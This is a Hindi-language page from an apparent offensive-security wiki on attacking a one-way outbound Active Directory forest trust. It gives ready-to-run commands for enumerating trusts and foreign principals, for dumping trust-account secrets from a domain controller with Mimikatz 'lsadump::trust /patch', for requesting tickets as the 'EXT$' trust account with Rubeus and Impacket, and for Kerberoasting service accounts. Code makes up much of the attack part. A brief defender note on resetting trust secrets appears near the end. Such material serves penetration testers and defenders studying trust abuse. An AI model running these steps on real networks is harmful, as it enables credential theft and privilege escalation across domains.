# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>बाहरी फ़ॉरेस्ट डोमेन - एकतरफ़ा (आउटबाउंड)

{{#include ../../banners/hacktricks-training.md}}

इस परिदृश्य में **आपका डोमेन** , किसी **अलग डोमेन/फ़ॉरेस्ट** के प्रिंसिपलों को कुछ **विशेषाधिकार** **सौंप रहा है**।

## <span class="translation-source-anchor" id="enumeration"></span>गणना

### <span class="translation-source-anchor" id="outbound-trust"></span>आउटबाउंड ट्रस्ट

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

यदि आपके पास AD मॉड्यूल उपलब्ध है, तो **Trusted Domain Object (TDO)** का सीधे निरीक्षण भी करें। इससे आपको LDAP-समर्थित कच्चा ट्रस्ट डेटा मिलता है, जिसकी बाद में यह तय करते समय ज़रूरत होगी कि आसान रास्ता **FSP/ग्रुप का दुरुपयोग** है या **ट्रस्ट-अकाउंट का दुरुपयोग**:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

आपको यह भी पता लगाना चाहिए कि `CN=ForeignSecurityPrincipals` के विदेशी प्रिंसिपलों को वास्तव में कहाँ पहुँच प्रदान की गई थी। आम तौर पर ये अच्छे अवसर होते हैं:

- आपके मौजूदा डोमेन के किसी सर्वर/DC पर **स्थानीय एडमिन**
- ऐसे **कस्टम डोमेन ग्रुप** की सदस्यता जिसके पास उपयोगकर्ताओं/कंप्यूटरों/GPO पर ACL हैं
- **कंप्यूटर ऑब्जेक्ट** में संशोधन के अधिकार, जो ट्रस्ट कॉन्फ़िगरेशन की अनुमति होने पर बाद में [RBCD](resource-based-constrained-delegation.md) का रास्ता बन सकते हैं

## <span class="translation-source-anchor" id="trust-account-attack"></span>ट्रस्ट-अकाउंट पर हमला

जब डोमेन/फ़ॉरेस्ट **B** से डोमेन/फ़ॉरेस्ट **A** तक एकतरफ़ा ट्रस्ट बनाया जाता है (**B, A पर भरोसा करता है**), तो **B** के लिए एक **ट्रस्ट अकाउंट** **A** में बनाया जाता है। **A** के आउटबाउंड-ट्रस्ट परिप्रेक्ष्य में यह उपयोगी है, क्योंकि यदि बाद में आप **B** (भरोसा करने वाले पक्ष) से समझौता कर लेते हैं, तो वहाँ से ट्रस्ट सीक्रेट निकालकर `B$` के रूप में वापस **A** से प्रमाणित हो सकते हैं।<sup>[[1]](#references)</sup>

यहाँ समझने योग्य मुख्य बात यह है कि उस ट्रस्ट अकाउंट का पासवर्ड और Kerberos सामग्री, **भरोसा करने वाले** डोमेन के किसी Domain Controller से निम्न तरीके से निकाली जा सकती है:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

यह इसलिए काम करता है क्योंकि **भरोसा प्राप्त करने वाले** डोमेन में बनाया गया ट्रस्ट अकाउंट एक सक्रिय प्रिंसिपल होता है, जिसे वहाँ सामान्य डोमेन उपयोगकर्ता के मूलभूत अधिकार मिल जाते हैं। अक्सर LDAP की गणना शुरू करने, टिकटों का अनुरोध करने और अगला विशेषाधिकार-वृद्धि मार्ग खोजने के लिए इतना काफ़ी होता है।<sup>[[1]](#references)</sup>

ऐसे परिदृश्य में जहाँ `ext.local` **भरोसा करने वाला** डोमेन है और `root.local` **भरोसा प्राप्त करने वाला** डोमेन है, `root.local` के भीतर `EXT$` नाम का एक उपयोगकर्ता अकाउंट बनाया जाता है। `ext.local` से ट्रस्ट कुंजियाँ निकालने पर ऐसे क्रेडेंशियल मिलते हैं जिनका उपयोग `root.local` पर `root.local\EXT$` के रूप में किया जा सकता है:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

इसके बाद, **RC4** कुंजी का उपयोग करके `root.local` के भीतर `root.local\EXT$` के रूप में प्रमाणित हों:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

फिर उस प्रिंसिपल के रूप में भरोसा प्राप्त डोमेन की गणना करें; उदाहरण के लिए, `root.local` में किसी उच्च-मूल्य वाले SPN पर Kerberoasting करें:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Linux से

यदि आपने **RC4** ट्रस्ट-अकाउंट कुंजी प्राप्त कर ली है, तो Linux से भी यही तरीका Impacket के साथ काम करता है:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

यदि **RC4** स्वीकार न हो, तो प्राप्त **सादे टेक्स्ट वाले पासवर्ड** (या उससे निकाली गई **AES** कुंजियों) का उपयोग करें और उस शुरुआती पहुँच-बिंदु से सामान्य [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) और [Kerberoast](kerberoast.md) वर्कफ़्लो अपनाएँ।

### <span class="translation-source-anchor" id="key-material-gotchas"></span>कुंजी-सामग्री से जुड़ी सावधानियाँ

**ट्रस्ट कुंजियों** और **ट्रस्ट-अकाउंट क्रेडेंशियल** को एक न समझें:<sup>[[1]](#references)</sup>

- एकतरफ़ा ट्रस्ट में, दोनों पक्ष एक **TDO** संग्रहीत करते हैं, लेकिन वास्तविक **`EXT$` उपयोगकर्ता खाता केवल विश्वसनीय डोमेन में मौजूद होता है**।
- ट्रस्ट खाते का वर्तमान पासवर्ड, TDO के ट्रस्ट सीक्रेट (`NewPassword` / वर्तमान ट्रस्ट कुंजी) में प्रतिबिंबित होता है।
- **RC4** ट्रस्ट कुंजी, ट्रस्ट खाते के रूप में `asktgt` में दोबारा इस्तेमाल करने के लिए सबसे आसान आर्टिफ़ैक्ट है; डिफ़ॉल्ट सेटअप में यह आमतौर पर काम करने वाला एन्क्रिप्शन प्रकार होता है, क्योंकि ट्रस्ट खाते का `msDS-SupportedEncryptionTypes` अक्सर रिक्त होता है।
- अगर आप **AES ट्रस्ट कुंजियों** के बारे में सोच रहे हैं, तो याद रखें कि वे ट्रस्ट खाते की AES कुंजियों के साथ परस्पर बदली नहीं जा सकतीं, क्योंकि उनके सॉल्ट अलग-अलग होते हैं।

इसलिए, इस पेज की तकनीक के लिए, निकाली गई **RC4** सामग्री या पुनर्प्राप्त **सादा-पाठ** पासवर्ड में से किसी एक को प्राथमिकता दें।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>सादा-पाठ ट्रस्ट पासवर्ड प्राप्त करना

पिछले फ़्लो में **सादा-पाठ पासवर्ड** की जगह ट्रस्ट हैश का इस्तेमाल किया गया था (इसे भी **mimikatz से निकाला जाता है**)।<sup>[[1]](#references)</sup>

सादा-पाठ पासवर्ड पाने के लिए, mimikatz के \[ CLEAR ] आउटपुट को हेक्साडेसिमल से बदलें और नल बाइट `\x00` हटाएँ:<sup>[[1]](#references)</sup>

![ट्रस्ट खाते पर हमला - सादा-पाठ ट्रस्ट पासवर्ड प्राप्त करना: सादा-पाठ पासवर्ड पाने के लिए, mimikatz के ( CLEAR ) आउटपुट को हेक्साडेसिमल से बदलें और नल बाइट हटाएँ...](<../../images/image (938).png>)

कभी-कभी, ट्रस्ट संबंध बनाते समय, उपयोगकर्ता को ट्रस्ट के लिए पासवर्ड टाइप करना पड़ता है। इस प्रदर्शन में, कुंजी मूल ट्रस्ट पासवर्ड है और इसलिए इसे मनुष्य पढ़ सकता है। कुंजी के रोटेट होने पर (डिफ़ॉल्ट: हर 30 दिन में), सादा-पाठ आमतौर पर पढ़ने योग्य नहीं रह जाता, लेकिन तकनीकी रूप से इस्तेमाल किया जा सकता है।<sup>[[1]](#references)</sup>

सादा-पाठ पासवर्ड का इस्तेमाल ट्रस्ट खाते के रूप में सामान्य प्रमाणीकरण के लिए किया जा सकता है। यह ट्रस्ट खाते की Kerberos गुप्त कुंजी से TGT माँगने का विकल्प है। यहाँ, `ext.local` से `root.local` में `Domain Admins` के सदस्यों की जानकारी पूछी जा रही है:<sup>[[1]](#references)</sup>

![ट्रस्ट खाते पर हमला - सादा-पाठ ट्रस्ट पासवर्ड प्राप्त करना: सादा-पाठ पासवर्ड का इस्तेमाल ट्रस्ट खाते के रूप में सामान्य प्रमाणीकरण के लिए किया जा सकता है; यह TGT माँगने का विकल्प है...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>व्यावहारिक सीमाएँ

> [!WARNING]
> ट्रस्ट खाते असुविधाजनक प्रिंसिपल होते हैं। **RUNAS / console / RDP** जैसे इंटरैक्टिव लॉगऑन यहाँ अपेक्षित तरीका नहीं हैं, और **NTLM** प्रमाणीकरण के प्रयास `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT` त्रुटि के साथ विफल हो सकते हैं। इसके बजाय, **Kerberos नेटवर्क लॉगऑन** (`asktgt`, LDAP, CIFS, Kerberoast) की योजना बनाएँ।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>स्थायित्व / सफ़ाई संबंधी टिप्पणी

अगर रक्षकों को पता चलता है कि ट्रस्ट करने वाला डोमेन हैक हो गया है, तो उन्हें `netdom trust ... /resetOneSide ...` का उपयोग करके **दोनों पक्षों** पर ट्रस्ट सीक्रेट बदल देना चाहिए। ऑपरेटर के नज़रिए से यह इसलिए अहम है, क्योंकि **मैन्युअल रीसेट से पुरानी ट्रस्ट सामग्री तुरंत अमान्य हो जाती है**, जबकि ट्रस्ट पासवर्ड का सामान्य रोटेशन, बदलाव के दौरान वर्तमान और पिछली वैल्यू को बनाए रखता है।<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [डोमेन के बीच सुरक्षा सीमा के रूप में SID फ़िल्टर? (भाग 7) – ट्रस्ट खाते पर हमला – ट्रस्ट करने वाले से विश्वसनीय तक](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [AD फ़ॉरेस्ट रिकवरी – ट्रस्ट पासवर्ड रीसेट करना](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
